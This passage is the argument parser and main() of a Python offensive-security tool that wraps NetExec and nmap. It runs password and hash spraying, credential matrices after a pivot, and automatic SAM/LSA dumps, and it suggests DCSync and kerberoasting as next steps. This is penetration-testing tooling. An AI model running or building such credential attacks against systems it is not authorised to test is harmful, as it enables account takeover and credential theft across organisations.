             "password policy first and only sprays if a lockout is in force.")

    matrix = p.add_argument_group("NEXT-HOP MATRIX  (post-pivot decision)")
    matrix.add_argument("--matrix", action="store_true",
        help="After a pivot, run the whole ledger (every -u x -p/-H, as a domain "
             "login AND with --local-auth) across the given hosts over "
             "SMB/WinRM/RDP/MSSQL (LDAP is skipped by default — SMB already "
             "proves a domain cred, and LDAP is the slow probe over a pivot; add "
             "it with --protocols smb,ldap,...). Prints one host x cred x protocol "
             "table of valid/admin/reason, free evidence (shares, logged-on, "
             "sessions) on the best login, and the mechanical next step "
             "(DC admin -> DCSync; host/MSSQL admin -> loot+re-run; domain user "
             "-> roast+BloodHound). Shows only the creds that land (-v for the "
             "full grid). Runs in parallel on a no-lockout link; the lockout "
             "pre-flight makes it serial + paced unless --no-ad.")

    out = p.add_argument_group("OUTPUT")
    out.add_argument("-o", "--output",
        metavar="FILE",
        help="Path for the nxc raw log. Default: YYYY-MM-DD_HH-MM-SS.txt")
    out.add_argument("--creds-file", metavar="FILE",
        help="Append confirmed valid credentials to a TSV file.")
    out.add_argument("--json-output", metavar="FILE",
        help="Write full structured results to a JSON file.")
    out.add_argument("-S", "--save", metavar="FILE",
        help="Save all formatted output to a plain-text file (ANSI stripped).")
    out.add_argument("--script", metavar="FILE",
        help="Write a ready-to-run bash script of all suggested commands. "
             "Script is chmod +x'd automatically.")

    misc = p.add_argument_group("MISC")
    misc.add_argument("--no-enum", action="store_true",
        help="Skip the automatic credentialed enumeration that runs on a valid "
             "login (shares + logged-on users, SAM/LSA dumps on an admin hit, "
             "GPP/autologin cred hunt on a DC). On by default.")
    misc.add_argument("--auto-enum", action="store_true",
        help=argparse.SUPPRESS)   # back-compat no-op: enumeration is now default-on
    misc.add_argument("--no-deleg", action="store_true",
        help="Skip the automatic read-only AD enrichment (delegation / roastability "
             "/ MachineAccountQuota LDAP checks) that runs on a valid DC login.")
    misc.add_argument("--no-notify", action="store_true",
        help="Don't send a desktop popup on each hit / at the end. On by default "
             "when notify-send and a display are present (silent over SSH with no X).")

    recon = p.add_argument_group("RECON (nmap service scan)")
    recon.add_argument("--no-nmap", action="store_true",
        help="Skip the nmap service scan (host discovery + nxc only).")
    recon.add_argument("--ports", nargs="+", metavar="PORT",
        help="Service-scan only these ports: 80,21  or  80 21  or  4505-4506. "
             "(-p is the password, so ports use --ports.)")
    recon.add_argument("--quick", action="store_true",
        help="Scan only nmap's top ports (see --nmap-top) instead of all 65535, "
             "everywhere. Faster, and it misses things.")
    recon.add_argument("--deep", action="store_true",
        help=f"Full all-65535-port nmap on every host from the start. Spray "
             f"otherwise scans nothing on hosts without a hit and the top "
             f"{NMAP_SPRAY_QUICK_TOP} ports on hosts where a credential landed.")
    recon.add_argument("--full", action="store_true", help=argparse.SUPPRESS)   # alias for --deep
    recon.add_argument("--nmap-top", type=int, default=None, metavar="N",
        help="Scan only the top-N TCP ports (implies --quick). Default off: full scan.")
    recon.add_argument("--nmap-rate", type=int, default=5000, metavar="N",
        help="nmap --min-rate. Default: 5000.")
    recon.add_argument("--nmap-timeout", type=int, default=300, metavar="SEC",
        help="Max seconds per nmap stage. Default: 300.")
    recon.add_argument("--tunnel", action="store_true",
        help="Force pivot-tunnel mode for every target: gentler nmap timing + "
             "retries, and calibrate concurrency to the link (below). "
             "Auto-detected per-target otherwise; use this for a double-pivot "
             "the route table can't see as lossy.")
    recon.add_argument("--no-calibrate", action="store_true",
        help="Skip the automatic link-speed calibration that runs over a tunnel "
             f"(measures RTT + loss under load and sizes workers to it); fall "
             f"back to the fixed {TUNNEL_TARGET_CAP}-target/{TUNNEL_WORKERS_CAP}-"
             "worker cap instead.")
    misc.add_argument("-w", "--workers", type=int, default=DEFAULT_WORKERS,
        metavar="N",
        help=f"Parallel workers per target. Default: {DEFAULT_WORKERS}.")
    misc.add_argument("--target-workers", type=int, default=DEFAULT_TARGET_WORKERS,
        metavar="N",
        help=f"Parallel targets in normal mode. Default: {DEFAULT_TARGET_WORKERS}.")
    misc.add_argument("-q", "--quiet", action="store_true",
        help="Suppress banner and next-steps section.")
    misc.add_argument("-v", "--verbose", action="store_true",
        help="Show [-] failure lines for every attempt.")
    misc.add_argument("--no-color", action="store_true",
        help="Disable ANSI colour output.")
    misc.add_argument("--debug", action="store_true",
        help="Print full Python tracebacks on errors.")

    return p.parse_args()


def main() -> int:
    args = parse_args()

    # -U / -P: explicit list files. They fill -u / -p, which already accept a file.
    for flag, path, dest in (("-U", args.user_file, "user"), ("-P", args.pass_file, "password")):
        if not path:
            continue
        if getattr(args, dest):
            print(f"{RED}{BOLD}Error:{RESET} use {flag} or -{dest[0]}, not both.", file=sys.stderr); return 1
        if not os.path.isfile(path):
            print(f"{RED}{BOLD}Error:{RESET} {flag} file not found: {path}", file=sys.stderr); return 1
        setattr(args, dest, path)

    portlist = ""
    if args.ports:
        portlist = ",".join(x.strip(",") for x in args.ports if x.strip(","))
        if not re.fullmatch(r"\d{1,5}(-\d{1,5})?(,\d{1,5}(-\d{1,5})?)*", portlist):
            print(f"{RED}{BOLD}Error:{RESET} --ports takes numbers, e.g. 80,21 or 4505-4506 "
                  f"(got '{portlist}').", file=sys.stderr); return 1
    configure_colors(args.no_color)

    if not shutil.which("nxc"):
        print(f"{RED}{BOLD}Error:{RESET} 'nxc' (NetExec) not found on PATH.\n"
              f"  Install: pip install netexec", file=sys.stderr)
        return 1

    if args.kerberos and (args.password or args.hash):
        print(f"{RED}{BOLD}Error:{RESET} -k cannot combine with -p or -H.",
              file=sys.stderr); return 1

    # Flag-combo warnings: silent precedence between recon flags has bitten the
    # user more than once. Name the winner so intent is never ambiguous.
    def _warn(msg: str) -> None:
        print(f"{YELLOW}{BOLD}[!]{RESET} {msg}", file=sys.stderr)
    if args.ports and (args.nmap_top is not None or args.quick):
        _warn("--ports overrides --nmap-top / --quick (service-scan runs on exactly the ports you named)")
    if args.full and (args.quick or args.nmap_top is not None):
        _warn("--full ignored: --quick / --nmap-top win (--full is already the default)")
    if args.kerberos and not os.environ.get("KRB5CCNAME"):
        _warn("-k given but KRB5CCNAME is not set — nxc will have no ticket cache to use (export KRB5CCNAME=/path/to/ccache)")
    if args.spray and not (args.password or args.hash or args.kerberos):
        print(f"{RED}{BOLD}Error:{RESET} --spray needs at least one secret (-p / -H / -k).",
              file=sys.stderr); return 1
    if args.matrix and not (args.password or args.hash or args.kerberos):
        print(f"{RED}{BOLD}Error:{RESET} --matrix needs the ledger — at least one secret "
              f"(-p / -H / -k) alongside -u/-U.", file=sys.stderr); return 1
    if args.matrix and args.spray:
        print(f"{RED}{BOLD}Error:{RESET} --matrix and --spray are different modes; pick one.",
              file=sys.stderr); return 1
    # Creds are optional: pure recon runs with no -u at all. If a user IS given,
    # a secret must come with it.
    if args.user and not args.kerberos and not args.password and not args.hash:
        print(f"{RED}{BOLD}Error:{RESET} -u given but no secret — add -p, -H, or -k "
              f"(or drop -u for recon-only).", file=sys.stderr); return 1

    # Install Tee before anything prints
    tee: Tee|None = None
    if args.save:
        try:
            tee = Tee(args.save); sys.stdout = tee
        except OSError as exc:
            print(f"{RED}{BOLD}Error:{RESET} cannot open save file: {exc}",
                  file=sys.stderr); return 1

    try:
        raw_targets = read_value_or_file(args.target)
        targets     = expand_targets(raw_targets, args.max_cidr_hosts)
        if not targets:
            raise ValueError("No targets after expansion.")
        users     = read_value_or_file(args.user) if args.user else []
        passwords = read_value_or_file(args.password) if args.password else []
        hashes    = read_value_or_file(args.hash)     if args.hash     else []

        # Drop autologon '?' sentinels so a spray doesn't waste a round on a
        # non-username. If every row was a sentinel, say so and exit.
        users, dropped = _filter_sprayable_users(users)
        if dropped:
            print_info("[!]", f"skipped {dropped} '?'-prefixed autologon placeholder(s) from user list")
        if args.user and not users:
            raise ValueError("user list is only autologon '?'-sentinels — nothing to spray")

        # Reject hashes nxc cannot consume (DCC2 / $krb5*) before they
        # become failed-login events on the target.
        if hashes:
            hashes, rejections = _filter_sprayable_hashes(hashes)
            for r in rejections:
                print_info("[!]", f"rejected hash: {r}")
            if args.hash and not hashes:
                raise ValueError("no sprayable hashes left after filtering (use hashcat with the mode suggested, then pass the cleartext as -p)")
        protocols = parse_protocol_list(args.protocols)
        if not protocols:
            raise ValueError("No protocols selected.")
        log_file   = args.output or datetime.now().strftime("%Y-%m-%d_%H-%M-%S") + ".txt"
        extra_hash = hashes[0] if hashes else None

        runner = NxcPlus(
            targets=targets, users=users, passwords=passwords,
            hashes=hashes, kerberos=args.kerberos,
            protocols=protocols, log_file=log_file,
            creds_file=args.creds_file, json_out=args.json_output,
            save_file=args.save, script_file=args.script,
            workers=args.workers, target_workers=args.target_workers,
            quiet=args.quiet, verbose=args.verbose,
            debug=args.debug, no_port_probe=args.no_port_probe,
            extra_hash=extra_hash,
            spray=args.spray, spray_delay=args.spray_delay, matrix=args.matrix,
            auto_enum=not args.no_enum, timeout_skip=args.timeout_skip,
            deleg=not args.no_deleg, domain=args.domain,
            notify=not args.no_notify,
            force_tunnel=args.tunnel, no_ad=args.no_ad,
            no_calibrate=args.no_calibrate,
            deep=args.deep or args.full,
            # user chose a specific nmap depth -> spray won't apply its top-N
            # default or the full-on-hit upgrade.
            nmap_depth_explicit=bool(args.quick or args.nmap_top is not None or args.ports),
            # --nmap-top N implies top-N scan (don't require --quick as well).
            # --quick alone keeps its default top-1000.
            nmap=not args.no_nmap,
            nmap_full=not (args.quick or args.nmap_top is not None),
            nmap_top=args.nmap_top if args.nmap_top is not None else 1000,
            nmap_rate=args.nmap_rate,
            nmap_timeout=args.nmap_timeout,
            nmap_portlist=portlist,
        )
    except ValueError as exc:
        print(f"{RED}{BOLD}Error:{RESET} {exc}", file=sys.stderr)
        if tee: tee.close()
        return 1

    interrupted = {"n": 0}
    def _sigint(_sig, _frame):
        interrupted["n"] += 1
        if interrupted["n"] == 1:
            sys.stderr.write("\r\033[K\n[!] Cancelling — Ctrl-C again to force.\n")
            sys.stderr.flush()
            runner.cancel()
        else:
            os._exit(130)
    signal.signal(signal.SIGINT, _sigint)

    try:
        return runner.run()
    except KeyboardInterrupt:
        runner.cancel(); return 130
    finally:
        if tee: tee.close()


if __name__ == "__main__":
    sys.exit(main())
